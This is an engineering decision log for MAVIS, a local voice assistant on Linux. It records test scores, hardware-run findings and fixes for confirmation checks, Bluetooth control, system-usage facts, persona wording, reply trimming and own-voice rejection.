**What happened:** `check_eleven.py` on the user's machine scored 8/12 on answers, 10/12 on requests and 6/6 on outcomes. Every yes was caught. Every no ("No, leave it.", "Nope.", "Don't.") came back as something else, and the built-in model then picked closing a window. "I asked you to close the terminal, not the browser" picked closing Brave. The two misses on requests were in the check, not MAVIS: "Open Brave" picked the website, which MAVIS turns into the app (§74), and the check's window list left out the line counting workspaces.

`check_yesno.py` tried four wordings on 19 answers:

| Wording | Right | Wrong |
|---|---|---|
| yes / no / other | 13 | 6 noes as other |
| the same, capitals allowed | 13 | the same |
| agree / refuse / other | 17 | "Leave it open." as **agree**; one no as other |
| two questions (yes? no?) | 12 | noes as other, "Leave it open." as yes |

The work model, given the answers that are neither with confirm taken away, said it would leave Brave open for all seven noes (none ran), closed kitty for "close kitty instead" and for "the terminal, not the browser", explained the question for "What did you say?", held off for "I'm not sure", and picked closing Brave for "Mavis?", which asks the question again.

**Decision:**
- **Both wordings are asked.** Yes needs yes from the first and agree from the second; no from either cancels. Scored on the same 19, that's every yes, five of the seven noes, and nothing wrong taken for a yes.
- **Anything else goes to the work model,** with confirm taken away and cancel kept. The built-in model picked closing something for the noes it missed.

**Considered:**
- **agree / refuse / other alone:** the best score, but it took "Leave it open." for a yes, and that would have closed Brave.
- **Capitals:** changed nothing.

**Evidence:**
- **Measured:** the two checks above, on the user's RTX 4050: 0.06–0.15 s per one-word check on the built-in model; 4–9 s on the work model, loading included.
- **Proven:** a dry run with a stand-in model: yes confirms after both checks, a refusal cancels, "agree" without "yes" goes to the work model, and what it gets can't confirm but can cancel.
- **Measured, run as one** (`check_eleven.py` again): answers 19/19, requests 12/12, outcomes 6/6. Every yes confirmed after both checks (0.26 s); five noes cancelled straight away (0.1–0.3 s); the two others and every answer that was neither went to the work model (4–12 s, the model swap included), which closed nothing it wasn't asked to. "Wait, which window?" and "Mavis?" picked closing Brave, which asks the question again.
- **Still slow, but right:** "What's the battery at?", "Is Bluetooth on?" and "How many workspaces?" went to the work model (4–7 s) instead of being answered from the facts. Answering every question from the facts on the built-in model would also answer "how much disk space is free?" from them, with made-up numbers, so it stays.

---

## 81. The eleventh run (2026-12-05)

**What happened:** about 17 minutes, free-form. The yes check, the timeouts and one model on the graphics card held up: "Let's close it", "Yes, close it" and "Yeah, sure, run it" confirmed; "Closet Mavis" didn't close anything it wasn't asked to; the disk, the time, sums and jokes were answered. The first request went to the work model, which then stayed loaded for the whole session as it was in use. What went wrong:

1. **Worded from the user's side:** "You've opened Timeshift for me", "You've locked the screen for me", "That kitty window is the one you run in".
2. **Talk taken for actions:** "I think this should be it for today, thank you" and "Thank you, Mavis" locked the screen; "Oh, wait, sorry" turned Bluetooth on (it was already on).
3. **Promises without doing:** "Update my system" got "I'll start the system update", "Try it again" got "Let me run the command", and nothing ran. Allowing a reply after thinking (§79) let the model say it would act instead of acting.
4. **"Stop" after talking over MAVIS** paused nothing (no player was open) and said so, though the speech had already stopped.
5. **Nothing found taken for a failure:** `pacman -Qu` ends with 1 when there's nothing to update; MAVIS said the command failed, three times.
6. **Follow-ups dropped:** three, said 10 to 14 seconds after MAVIS finished, without its name.
7. **"Close whatever window you just opened"** was refused as naming something never said.
8. **"Packages updated yesterday"** looked up today only (`system_changes 1`), and the package names were never looked up.

**Decision:**
- **A worked example of a done action** ("I've opened Files.") in the outcome examples.
- **Every action picked for what the user said gets the one-word check, now do, tell or chat** ("tell" and "chat" are answered in words). It was asked only of questions; thanks and apologies are statements.
- **After thinking about something to do, a statement gets a call, a question or a result may get a reply.** That keeps §79's fix for "how many workspaces?" without promises in place of actions.
- **"Stop" within 10 seconds of MAVIS being talked over** does nothing more.
- **A command that prints nothing and ends with a small number** is told as nothing matching.
- **Replies without the name count for 15 seconds** instead of 8.
- **The app MAVIS just opened** counts as named.
- **`system_changes` says 1 is today only and yesterday needs 2; `update_details` says it has the package names.**

**Not yet:** connecting a Bluetooth device ("connect to U5"), looking up a release date online, counting pending updates. They're new abilities, on the list after this.

**Evidence:**
- **Measured,** from the run's log: the cases above, with their timings; 4–6 s for requests the work model thought through, 0.4–1.3 s for the rest.
- **Proven:** 316 + 319 tests pass, including "stop" right after being talked over, an empty result with exit 1, and the app just opened. Clippy shows the same 25 warnings; ruff is clean. A dry run with a stand-in model: thanks picked as an action is answered after "chat"; a statement thought through ends in a call, on both models; questions keep the reply.
- **Reasoned, not run:** how well the built-in model tells "do" from "chat" on statements, and the wording with the new example. `check_twelve.py` measures both on the user's machine.

---

## 82. Bluetooth devices, system usage, and thanks that went to the work model

**Request:** after the eleventh run, the user wanted "connect to U5" to work, and MAVIS to say what's using the processor, memory and graphics card, and how hot things are, exactly.

**`check_twelve.py`:** requests 21/22, outcomes 9/9, answers 19/19. The one miss: "Thank you, Mavis." went to the work model (the built-in model's quick pick was a look-up that gets thought through), and after thinking a statement now has to end in a call (§81), so it picked `remember`. MAVIS wouldn't have stored it ("User thanked Mavis" isn't what was said), but it's the wrong answer. "Update my system" picked `system_changes`, an action but the wrong one; updating comes with the installer.

**Decision:**
- **The do, tell or chat check runs before a job is handed over** or thought through too. "chat" is answered straight away; a question for a command still goes on.
- **Look-ups skip the check:** a question whose answer is the action (`system_usage`) would otherwise be answered from facts that don't have it.
- **`bluetooth_connect <device>` and `bluetooth_disconnect <device>`.** The name is matched against the paired devices (same name, or one inside the other, ignoring case and spaces), never guessed: an unknown name is told with the paired ones. Connecting turns Bluetooth on first and gives up after 20 seconds. bluetoothctl's own words are read, since some versions end with 0 after a failure. The facts list the paired devices.
- **`system_usage`:** read when asked, in about half a second: processor busy over 0.5 s, load, memory and swap, the five apps using the most processor and the most memory (an app's processes added together, named by program or by script for interpreters), temperatures by kind (processor, built-in graphics, SSD, laptop body, Wi-Fi card, battery), NVIDIA cards through `nvidia-smi` with the apps using them, and AMD graphics from the driver's files. One fact, worded by the model for the question asked.

**Considered:**
- **Usage in every request's facts:** half a second added to every request, and a lot of numbers for questions that don't need them.
- **Letting the model run `top`:** it ran `top -c`, which needs a terminal, and failed.

**Evidence:**
- **Measured:** `check_twelve.py` as above; `system_usage` read in 0.51 s on a test machine.
- **Proven:** 325 + 328 tests pass, including the processor and process readings, app names, memory, `nvidia-smi` lines, the description, paired devices by spoken name, and both actions in the planner. Clippy shows the same 25 warnings; ruff is clean. A dry run with a stand-in model: thanks whose quick pick was a look-up is answered without handing over; a usage question goes to the look-up without the check.
- **Reasoned, not run:** whether the built-in model picks `system_usage` and `bluetooth_connect` for these questions, and words the usage well. `check_thirteen.py` measures that. Connecting a real device needs the hardware run.

---

## 83. The usage look-up drew in questions the facts answer

**What happened:** `check_thirteen.py` scored requests 24/28, outcomes 9/9. Every usage question reached `system_usage`, both device names reached `bluetooth_connect`, and thanks, "Oh, wait, sorry" and "Mavis?" got replies. But "What's the active window?", "How many workspaces?", "Am I connected to the internet?" and "What's the battery at?" also picked `system_usage`, and look-ups skip the do-or-tell check (§82), so nothing caught them. Worded from a reading, "What's eating up my RAM?" got the processor first and the wrong numbers, and "What's using my GPU?" never named the app: the whole reading was summarised instead of the question answered.

**Decision:**
- **The reading carries the question:** "They asked "…". Answer just that, in a sentence or two, from the facts and this reading." The facts go with it, so a question that reached the look-up by mistake is still answered, half a second later. A reply that says "they asked" isn't spoken.
- **The action says it's for what the facts don't have.**

**Considered:**
- **Putting look-ups back under the do-or-tell check:** "tell" would answer a usage question from facts without the numbers, which is worse than a slower right answer.

**Evidence:**
- **Measured:** `check_thirteen.py` as above, on the user's machine.
- **Proven:** 325 + 328 tests pass. Clippy shows the same 25 warnings; ruff is clean.
- **Measured, after** (`check_fourteen.py`): the narrower description changed nothing; the same four questions still picked the look-up. Worded from the question-first reading, RAM, CPU heat, GPU and battery questions were answered (Firefox 3.1 GB; 67°C; python3 2.2 GB; 64%), but "What's the active window?" got processor numbers: the window facts weren't in the note, and the small model answered from the note alone.
- **So the note now carries the device and window facts as well** ("Battery…", "The focused window is…", the open windows), not just the reading. `check_fifteen.py` measures it, with workspaces and the internet added.

---

## 84. A personality, the user's name now and then, and a word while it works

**Request:** after seeing how assistants that feel human do it, the user wanted MAVIS to have a personality: "warm and friendly and cheeky sidekick, I want both", using their name sometimes (greeting, thanks, after a long task), and a quick acknowledgement before slow jobs.

**Also measured** (`check_fifteen.py`): requests 28/28, outcomes 9/9; with the window facts in the note, the active window, battery, workspaces and internet were answered from a usage reading. "What's using my GPU?" mixed up apps and numbers.

**Decision:**
- **A personality paragraph opens the system prompt:** a warm, friendly sidekick with a cheeky streak; playful only when the moment is relaxed, never about mistakes, worries or anything serious; plain and helpful when something failed. Four example lines show the tone and carry no facts, so there's nothing to copy into a reply as if it were true.
- **The name:** rule 11 allows it once, for a greeting, thanks or the end of something long, not in most replies. It's taken out only if one of MAVIS's last three replies already used it (it was taken out of every reply after the first before).
- **A quick line when an answer is slow:** if nothing has come back two seconds after a request, MAVIS says one of the lines under `[persona]` in config.toml, never the same twice running, unless it's already speaking. It's an aside: kept out of the conversation the model sees. An empty list or 0 turns it off.

**Considered:**
- **Model-written acknowledgements:** the model is the thing that's busy. The lines are the user's to change, like the sites under `[media]`.
- **A filter for stock closers ("let me know if…"):** a list of phrases. The personality and its examples come first; the check counts them.
- **Speaking before the whole reply is written:** worth doing, but it touches streaming in the worker and the executor; later.

**Evidence:**
- **Proven:** 327 + 330 tests pass, including the lines read from config, not repeating, a slow answer acknowledged once as an aside, and none when the answer comes in time. Clippy shows the same 25 warnings; ruff is clean.
- **Reasoned, not run:** how the built-in model takes to the personality, how often it uses the name, and whether stock closers go. `check_sixteen.py` measures tone on eight remarks, alongside the earlier checks.

---

## 85. The personality, measured

**What happened:** `check_sixteen.py` scored requests 28/28, outcomes 9/9, personality 3/8. The name came in 3 replies of 8 (greeting, goodbye, thanks), as meant. Wrong:

1. **Talk reached the usage look-up:** "Good morning", "Ugh, my code won't compile again" and "You're kind of slow today" picked `system_usage`, and look-ups skipped the do-or-tell check (§82).
2. **"Tell me a joke" ended in `stop`:** the check said "tell", but the pick was a command that's thought through, and after thinking a statement must end in a call (§81).
3. **Stock closers and emoji stayed:** "How can I assist you today? 😊", "Let me know if there's anything else I can help with."
4. **An outcome took an example's words:** "there was no question waiting" came out as "I'll ask you if you want me to close Firefox", from the wording example.
5. **"What's using my GPU?"** mixed up the apps again.

**Decision:**
- **Look-ups get the do-or-tell check too;** only "chat" stops them, as "tell" still needs the reading.
- **Wanting words is thought through as a reply or a call,** not a call only, on both models.
- **What's spoken is tidied:** emoji go, and a last sentence that's only a closing offer ("let me know…", "anything else…", "how can I help…", "feel free…") goes if there's an answer before it. A whole reply is never removed. Rule 8 now also says no emoji.
- **The timed-out answer fact is plain:** "your question had already timed out, so their yes or no came too late."
- **The graphics card's apps are named as "the apps using it: …"** instead of in brackets.

**Considered:**
- **More examples for the closers:** the personality already has four, and the small model still added closers. Trimming one last sentence is safe and certain; the examples set the tone.

**Evidence:**
- **Measured:** `check_sixteen.py` as above.
- **Proven:** 327 + 330 tests pass. Clippy shows the same 25 warnings; ruff is clean. A dry run with a stand-in model: talk that picked the look-up is answered after "chat"; a joke wanted after a command pick ends in words; a thing to do still ends in a call. The tidy step on the closers seen: "Hello there! How can I assist you today? 😊" becomes "Hello there!"; a reply that's only "Let me know." stays.
- **Reasoned, not run:** `check_seventeen.py` measures it on the user's machine.

---

## 86. Disk space in the reading, offers anywhere, and the time with it

**What happened:** `check_seventeen.py` scored requests 28/28, outcomes 9/9, personality 7/8 (the name in 4 replies of 8). The joke was told, talk got replies, and the closers went from the end of replies. Left over:

1. **"How much disk space is free?" and "What time is it?" picked `system_usage`** (the check said "tell", which now goes on to the look-up), and the reading had neither disk space nor the time.
2. **Offers in the middle stayed:** "If you need anything else, feel free to ask. Have a great day!"; "I'm here to help you with anything you need!" wasn't caught.
3. **"Ugh, my code won't compile again"** was taken for something to do and went to the look-up.
4. **The timed-out answer** came out as "You've already timed out."

**Decision:**
- **The reading has free disk space** for each real disk (df, without memory-backed and image mounts, or the system's own mounts under a gigabyte), and **the note has the date and time** with the device and window facts.
- **Any sentence that's an offer is dropped,** not just the last, and "here to help" counts. A reply that's nothing but an offer stays.
- **The timed-out fact says whose question it was:** "the question you asked them had timed out before they answered".
- **Left:** a frustrated remark taken for something to do. It reaches the look-up, which answers from the question; it's one remark in eight.

**Evidence:**
- **Measured:** `check_seventeen.py` as above.
- **Proven:** 328 + 331 tests pass, including disks from df and their description. Clippy shows the same 25 warnings; ruff is clean. The tidy step on the replies seen: "You're welcome! If you need anything else, feel free to ask. Have a great day!" becomes "You're welcome! Have a great day!"

---

## 87. The twelfth run: Bluetooth names, Wi-Fi, and usage as a fact

**What happened:** the twelfth hardware run (a debug build). Bluetooth on and off, "already off", the quick "one moment" lines and ignoring its own voice all worked. Wrong:

1. **"What Wi-Fi am I connected to?"** got a Bluetooth device's name: the facts said Wi-Fi was connected but not to what.
2. **Paired devices were read out as connected:** the facts said "paired with A, B, C" after "connected to", and the small model merged them.
3. **"Delete <device> from my connected list"**, with the name misheard, went to disconnect with a name no device has. The user meant unpair, which MAVIS couldn't do.
4. **A sentence split by pauses** came in as pieces: an unclear one got "could you say that again?" and a clear one was taken as its own request.
5. **Questions near the usage look-up were pulled into it** (the Wi-Fi ones, "device list"), and its note, with every fact, was recited.
6. **"Can you connect to your pipe?"** connected a paired device nobody named.
7. **A connection that timed out** was said as "I couldn't connect", and "why not?" got a made-up reason.

**Decision:**
- **The Wi-Fi fact names the network** (the active connection, from nmcli without a scan), and **Bluetooth lists "also paired, not connected"** apart from the connected devices.
- **Device names allow for mishearing:** exact, then one inside the other, then the closest by edit distance if it's alike enough (0.55) and clearly closer than the next (by 0.15).
- **The device must be named in what was said,** a word of it at least, allowing for mishearing; otherwise MAVIS asks which, with the paired ones.
- **`bluetooth_forget` unpairs a device** (`bluetoothctl remove`); the gate asks first, as it has to be paired again to use.
- **bluez failures are put in words:** a page timeout is "the device didn't answer; it may be off, out of range, or connected to something else".
- **An unclear piece that starts within 1.5 s of the last utterance is dropped quietly** as the tail of a split sentence.
- **`system_usage` is gone as an action; the reading is in the facts.** The processor is measured between the start and end of speech, so the reading is ready by the time the words are, costs no wait, and doesn't count MAVIS's own work on what was said. The rest (memory, temperatures, disks, graphics cards) is read at the end of speech alongside transcription. Typed requests get what can be read at once, without the processor percent and graphics card. Three apps per list instead of five, as it's in every prompt.

**Found on review, before the run:**
- **The start mark could be late:** it was taken in the warm-up loop, which waits on the worker, so a busy worker held it back. Speech start and end now go to their own task, and a warm-up is skipped while one is still running.
- **The end mark and the split-sentence timing were taken when transcription got to the utterance,** which can be after the last one's transcription. The utterance now carries the time it ended, and the end mark is sent as it's shipped.
- **"Pro" was found inside "properly":** the named-device check now goes word by word; short parts must be said exactly.
- **The misheard name could be told back** ("I've connected Kidbird S Pro"): the plan now tells the device's real name.
- **A one-letter name matched any device containing it;** a part of a name must be two characters at least.

**Considered:**
- **Keeping the look-up with a narrower note:** the pull comes from the action itself; any question the facts seem not to answer goes there.
- **A longer end-of-speech silence:** 500 ms was set from a measured 450 ms longest dip inside speech, and more would slow every request. The pauses in this run were between thoughts, which no fixed silence fits.

**Evidence:**
- **Reasoned:** from the run's log, as above.
- **Proven:** 332 + 335 tests pass, including misheard names, devices never named, the network name from nmcli, connected and paired said apart, bluez failures in words, and the reading taken while speaking being the one used. Clippy shows the same 25 warnings; ruff is clean.
- **Not yet run:** the thirteenth hardware run. To watch: a usage question the quick pick sends to `run_command` goes to the work model to think (seconds, not instant), and the usage fact adds about a hundred tokens to every prompt.

---

## 88. The thirteenth run: carrying on talking, the work model, and promises

**What happened:** the thirteenth hardware run, a free-form session of about 15 minutes. Wi-Fi was named right, "connect my Bluetooth device to U5" worked, the joke landed, and own-voice rejection held. Wrong:

1. **Follow-ups were dropped as "not said to me" nine times.** Most came while MAVIS said "Give me a sec." or just after it answered: "Could you read that and summarize it for me?", "Did I last update my system?", "Open the file manager for me". Talking over MAVIS needed its name, and the "one sec" line counted as an answer, which also closed the window for a request still being worked on.
2. **Halves of requests were answered on their own:** "Mavis, could you?" got an update summary while "open the file manager for me" was dropped; "I want to know when…" got "when exactly?".
3. **Once the work model loaded, it answered everything,** as every use kept it loaded: "what's my battery at?" was thought through ("Hmm, let me think."), 3–10 s per answer, and came out as bare labels ("77%", "4%").
4. **Promises with nothing behind them:** "Let me check the current song in Firefox.", "Let me check again.", "I'll check your Bluetooth devices…".
5. **A file name heard a little off** ("Mavis Test Log" for mavis-test.log, "downwards" for Downloads) was tried once and reported missing; commands ran from the folder MAVIS was started in, not home.
6. **"What were those packages?"** got the same summary again: the update's details never named more than two packages.
7. **"What song is playing?"** couldn't be answered; a reply had markdown asterisks in it; a list of Wi-Fi networks came back as "several networks nearby".
8. **The worker logged every transcript,** including speech the core then dropped as not said to MAVIS.

**Decision:**
- **Asides aren't answers:** "one sec" lines are marked as asides. Speech over one, or after one, is judged as if MAVIS hadn't spoken, so a request still being worked on keeps its window.
- **Talking on over an answer counts** when the user was talking to MAVIS within the last 15 seconds; otherwise talking over it still needs its name.
- **The rest of a request supersedes the first half:** speech that starts within 1.5 s of the last utterance is marked as continuing it, and the answer to the first half, still being worked out, is dropped; the next request has both halves in the conversation.
- **Only handed-over jobs keep the work model loaded,** for 90 seconds (was 300, and any use extended it). Everyday requests go back to the built-in model soon after.
- **Promises to look something up are dropped from what's spoken,** like closing offers, and rule 14 says never to promise a check that isn't a call. Markdown is stripped.
- **A missing file says the name may be off** and to look for something like it in the home folder first; **commands run from the home folder** (and undo resolves paths from there).
- **The details of an update name its packages,** up to 25.
- **What's playing is a fact:** the track and artist from the media player, playing or paused.
- **An outcome may take a few sentences** when the user asked for a number, a list or details.
- **The worker logs no words** of what it transcribed, only how many; the core logs what was said to MAVIS.
- **Five apps per usage list again** (three left out the one asked about).

**Considered:**
- **Answering any speech while MAVIS works:** within 45 s of its name, as before; nearby talk after a quick answer still needs the name.
- **Unloading the work model right after each job:** reloading it for follow-ups costs seconds each; 90 s keeps a run of related questions on it.

- **"Hmm" is read out as "hum"** by the voice: the quick line is now "Okay, let me think.", and a "Hmm" the model writes is dropped from what's spoken.

**Left:** "pause whatever's playing" was heard as "post whatever's playing" and opened a search; "how many packages can be updated" ran `pacman -Qu`, which doesn't sync first (update counting is planned).

**Evidence:**
- **Reasoned:** from the run's log, as above.
- **Proven:** 337 + 340 tests pass, including talking on over an answer, asides not being answers, half a request not answered, an update's package names, and a track and artist from player metadata. Clippy shows the same 25 warnings; ruff is clean.
- **Not yet run:** the fourteenth hardware run.

---

## 89. The fourteenth run: promises, a second opinion, and misheard file names

**What happened:** the fourteenth hardware run, about 12 minutes. Follow-ups over "one sec" were heard, and halves of requests were superseded by the rest five times, as intended. Wi-Fi, volume and brightness, the CPU and RAM answers, and "what packages were updated today?" were right. Wrong:

1. **"I'll …" with nothing after it, six times:** "I'll check for a TXT file…", "I'll open the File Manager to check…", "I'll keep an eye on it." The promise filter missed them: the model writes a curly apostrophe ("I’ll"), and the verbs listed were too few. A reply that's only a promise was also kept whole, as nothing else was left.
2. **"Mavis, open File Manager" was decided as words,** twice, and answered with a promise. "Thank you, Mavis" was decided as think (4.6 s).
3. **Bare answers again:** "79%" for the battery, and "Wayland-protocols: Manages communication…" as a label.
4. **A file heard as "Mavis Test Log"** (mavis-test.log in home) wasn't found: the model searched ~/Logs and gave up, asking the user to check.
5. **"Move Firefox to workspace 2"** switched workspace: there was no way to move a window. "Open Firefox on workspace 2 and fullscreen it" did only the first part.
6. **Saying it again over "say that again?"** was dropped as not said to MAVIS: the unclear try didn't count as talking to it.
7. **"Hello" got "one moment" first,** as the answer took just over the 2 s before one is said. The voice tripped over "54°C".
8. **The worker still logged transcripts** in one more place ("STT result").

**Decision:**
- **Any "I'll …", "let me …" or "I'm going to …" sentence is dropped from what's spoken,** curly apostrophe or not ("let me know" stays an offer). **A reply that's nothing but a promise to do something MAVIS has actions for is acted on:** handed to the work model to think through, where it calls the action or answers.
- **A second opinion on words and think:** the do/tell/chat check (already run for actions) now also runs when the model decides on words or thinking. Words it wants done become an action; thinking it was just talk becomes a reply.
- **A reply that's only a number or a label is worded again** as a sentence by the work model.
- **A missing file comes back with the closest names in the home folder** (every word of it in the name, or close to it as a whole; three levels down, hidden folders skipped, five at most), so the model can use the right one.
- **`move_to_workspace <number> <app>`** moves an app's window (or the one in front) to a workspace, on niri and sway.
- **An unclear try said to MAVIS counts as talking to it.**
- **"One moment" waits 3 seconds,** and "54°C" is said as "54 degrees".
- **No transcript words in the worker's logs anywhere.**

**Considered:**
- **Acting on every "I'll …":** "I'll keep an eye on it" isn't an action; only promises to do what MAVIS has actions for are acted on.
- **Running the second opinion on think-and-tell too** ("is my Bluetooth connected?" was thought through): sums and plans are "tell" as well, and need the thinking.

**Left:** doing two things from one request ("open Firefox on workspace 2 and fullscreen it") still does the first only; chaining actions is its own piece of work.

**Evidence:**
- **Reasoned:** from the run's log, as above.
- **Proven:** 338 + 341 tests pass, including a misheard file name finding the file and hidden ones skipped. The new grammar compiles with llama.cpp. The promise and fit-to-say checks were run against this run's replies. Clippy shows the same 25 warnings; ruff is clean.
- **Not yet run:** the fifteenth hardware run.

---

## 90. The fifteenth run: speed, speaking straight after, and two things at once

**What happened:** the fifteenth hardware run, about five minutes (a debug build of the core; the models run in the worker either way). The greeting, the CPU answer in degrees, "what am I looking at?", and superseding half a request all worked. Wrong:

1. **Follow-ups were slow,** 3.5–4.5 s for chat ("I did not get that joke"): four model calls in a row (decide, quick pick, wants, reply). "Tell me a joke" was a "tell", handed to the work model: 10.7 s.
2. **"One moment" came just before quick answers:** at 3 s, with the answer at 3.4 s.
3. **Speaking straight after MAVIS wasn't registered:** speech that started before MAVIS's voice began was thrown away when it did. The VAD started over at the start of playback, in the middle of the user's sentence.
4. **The misheard file wasn't found:** "Mavis Text Log On" for mavis-test.log needed every word in the name.
5. **An answer ended in a stray word** ("…in the code." It): a closing quote after a full stop didn't count as the end of a sentence when trimming to three.
6. **"Open Firefox on workspace 2 and fullscreen it"** did only the first part, again.

**Decision:**
- **What they want is asked first, and decides most of it:** chat is answered at once (no decide, no quick pick); something to do or a question goes straight to the quick pick, which tells a named action (acted on, or answered from the facts) from a look-up (thought through). Deciding is kept for outcomes to tell. "Tell me something funny" is a worked example of chat.
- **"One moment" waits 5 seconds.**
- **Speech already under way when MAVIS starts speaking is kept;** talking on pauses MAVIS as any barge-in does.
- **Misheard file names are scored:** each word found as it is or misheard (edit likeness 0.7), most of the words enough (two thirds), or close as a whole; the best five, best first.
- **A sentence can end at a closing quote** when trimming a reply.
- **One request can take several actions.** After an action is done, the model is asked (with worked examples) whether any of the request is left: if so it picks the next action, otherwise it tells everything done for the request together. At most three steps; the same action twice in one request isn't done again.

**Found on review, before the run** (all in hearing the user straight after MAVIS speaks; the first should have been caught in earlier reviews):
- **The first 250 ms after MAVIS stopped were ignored outright,** to let its echo fade, so a reply started at once lost its first word. Now they're heard against the fading echo, as during playback.
- **MAVIS counted as still speaking for 1.2 s after its last word,** during the orb's flourish: a reply then was handled as talking over it (a barge-in, with echo thresholds). The voice flag now clears when the voice stops.
- **A listener cleared the voice flag on any "idle" or "error",** including a plan finishing while MAVIS was mid-sentence, leaving its voice unguarded; and it set the flag from events that could arrive late, leaving it on. It's gone: the speech queue alone sets and clears it.
- **Split-sentence timing counted the pre-roll** (up to a second of audio before the speech), so "the rest of the last request" reached nearly 3 s. The utterance now carries when speech was heard; the gap is from the end of the last one, 1 s.
- **Facts from elsewhere** (the mic too quiet) were told together with what was just done for the request; they're told alone.

**Considered:**
- **Keeping decide and adding the wants check,** as in §89: four calls before a reply. Wants alone separates talk, doing and asking; the quick pick separates answering from looking up.
- **Deciding whether to chain from the words** ("and"): a phrase rule. The more-or-done check reads the request.

**Trade-off:** a question that needs reasoning but no look-up (a sum, a plan) is now answered by the quick model without thinking it through first, unless the quick pick picks a look-up.

**Evidence:**
- **Reasoned:** from the run's log, as above.
- **Proven:** 341 + 344 tests pass, including speech kept when MAVIS starts talking, speech straight after MAVIS heard from its first word (fails on the old code), a misheard word in a file name, and one request taking several actions without repeating one. The more-or-done grammar compiles with llama.cpp. Clippy shows the same 25 warnings; ruff is clean.
- **Not yet run:** the sixteenth hardware run.

---

## 91. A full review of the conversation path

**What happened:** asked to check everything for hidden bugs, odd replies and MAVIS talking to itself, the whole path was read end to end: hearing (VAD, transcription, who it was said to), the planner, the permission gate, the executor and speech queue, the worker bridge and its lifecycle, and the worker (request handling, model choice, the reply's shaping). Found, several from earlier rounds of mine:

1. **Its own voice could be answered.** The own-voice check only ran while MAVIS was still speaking when the transcript came back; heard over its voice but transcribed after it stopped, MAVIS's words were taken for the user's. Clearing the speaking flag sooner (§90) widened that window.
2. **"One moment" was never treated as an aside** (§88 didn't work): the permission gate passed on only the plan, dropping the "aside" mark, so the speech queue recorded every "one sec" as an answer.
3. **One failed request killed the worker.** A lost answer was treated as a crash: dropping the process handle killed it (it's spawned to die with its handle), every model reloaded, and the request was sent again on top; two in a minute marked the worker unavailable for good. The worker also closed the connection, rather than answering, when a request raised an unexpected error. And the reword check (§89) called a property as a method, which raised exactly such an error.
4. **Stopping and pausing MAVIS waited for commands:** the executor handled them in the same queue as plans, so while a command ran (up to 30 s), talking over MAVIS or "stop" did nothing.
5. **A pause before a sentence started was ignored,** so MAVIS began speaking over the user; and a resume then could leave it held for good.
6. **Lists were cut to their first line:** replies were trimmed at the first line break, and generation stopped there.
7. **Short answers vanished from the conversation:** a user turn found anywhere inside MAVIS's previous reply ("no", "okay") was dropped as an echo, so the model never saw it in the history.
8. **"One moment" was cancelled by the wrong answer:** any response from the worker stopped it, including a summary or the answer to half a request.
9. **Errors were read out raw** ("Sorry, I encountered an error: …"), including ones from a background summary.
10. **"One moment" lines went into the conversation summary.**
11. **"I'll close it if you say so" lost its first sentence** to the empty-promise filter.
12. **The bridge's idle unload was dead code** (health checks kept it from ever being idle) that would have unloaded speech recognition, against the worker's own rule.

**Decision:** each fixed where it starts:
- **Utterances say whether they were heard over MAVIS's voice or its fading echo,** and those are checked against what it said, whenever the transcript comes back.
- **The gate passes the whole plan event on.**
- **A lost answer is a crash only if the worker process is gone;** otherwise the request fails and the worker keeps running. A worker that's alive but doesn't answer three health checks in a row is restarted. **The worker answers every request,** with an error if one fails. The reword check reads the property.
- **Stopping, pausing and resuming speech have their own listener** in the speech queue, apart from plans.
- **A pause holds the next sentence even before it plays;** resuming always clears it.
- **Line breaks become sentence ends,** both when trimming a reply and when deciding it's complete; three sentences still the most.
- **Only a whole reply heard back, or a long piece of one, counts as an echo** in the history.
- **Only the answer to the request waited on stops its "one moment".**
- **Errors are logged in full and said plainly** ("something went wrong on my side"); a failed summary is retried quietly.
- **Asides are kept out of the summary;** conditional and question sentences aren't empty promises.
- **The bridge no longer unloads the worker's models;** the worker manages its own.

**Evidence:**
- **Reasoned:** from reading the code paths above.
- **Proven:** 344 + 347 tests pass, including an aside staying an aside through the gate, a pause between sentences holding and releasing, "one moment" not cancelled by another request's answer, speech heard over the echo marked for the own-voice check, and speech in a quiet room not. List joining, the history's echo rule and the promise filter were run on examples. Clippy shows the same 25 warnings; ruff is clean.
- **Not yet run:** the sixteenth hardware run.

---

## 92. The sixteenth run: its voice cut off, the orb, and slow answers

**What happened:** a 5-minute run. MAVIS cut itself off and went slow:

1. **It paused or stopped its own reply.** Seven times its voice through the speakers passed the talking-over check. Two kinds:
   - **Louder words after a quieter passage:** its voice was remembered for only about 4 seconds, so a loud word after a quiet stretch looked like someone talking. Four of those came in one reply.
   - **Starting to speak while the user was mid-sentence:** my change in §90 carried on with no time to measure MAVIS's voice first, so its first word paused it at once.
2. **Its own sentence was answered.** "Today's update removed alacritty…" came back as "Update removed a lot." Two words of five matched in order, short of the own-voice check's four in five. It was taken for the user, cut the reply off, and started a command and a question about it: MAVIS talking to itself.
3. **"Let me think" on almost every question, 5 to 11 seconds.** Every question got a forced call first. The forced call was almost always a command or a look-up, which the work model then thought through, even when the answer was already in the facts ("am I on a window manager?" took 4.9 s, "what's on workspace 2?" 8.8 s).
4. **The orb was wrong half the time:**
   - It went blue (idle) after "one moment" while the answer was still coming.
   - It showed listening right after thinking.
   - It stayed listening or idle after MAVIS resumed a paused reply.
5. **"Workspace 1 has three windows: …" was taken for a label** and reworded. The rewording came out in the third person: "The user is using the mango window manager."
6. **"What's on your mind?" ended answers,** and was copied from one answer into the next.
7. **"No updates" with updates waiting:** `pacman -Qu` only knows what the last sync saw.
8. **`pacman -Qo` asked first,** though it only reads.

**Decision:**
- **Its voice is remembered at no less than 80% of its loudest in the reply.** It still decays between replies.
- **Already talking when MAVIS starts:** what was said goes on as it is. MAVIS's voice is then measured before anything can pause it.
- **Its own voice:** two words it said one after the other, making up half of what was heard, count as its own voice.
- **A question is answered straight away:** one completion that may reply or call. A reply is spoken. A look-up it chose is used. Only a command (or remembering) is thought through, by the work model. An action that changes something, chosen for a question, is answered in words instead.
- **The orb:**
  - The planner marks a request as being worked out. Until it's answered, asked about or fails, resting shows thinking, for at most a minute. A stop or an empty reply ends it.
  - "One moment" ends in thinking.
  - Between sentences it stays speaking.
  - Resuming a paused reply shows speaking again.
  - Shipping an utterance no longer resets hearing, so listening doesn't come back over thinking.
- **A label is one to three words before a colon.** A rewording talks to them as "you".
- **"…on your mind" and "what else can/do…" closers are dropped** like the other offers.
- **The facts say `pacman -Qu` only knows the last sync, and that `checkupdates` looks for new updates,** when it's installed. `checkupdates`, `paru -Qua`, `yay -Qua`, `pacman -Qo` and `pacman -Qq` run without asking.

**Considered:**
- **Raising the talking-over ratio** (1.3 to 1.6): it stopped catching the user talking over MAVIS in the tests. The floor fixes the cause, a short memory.
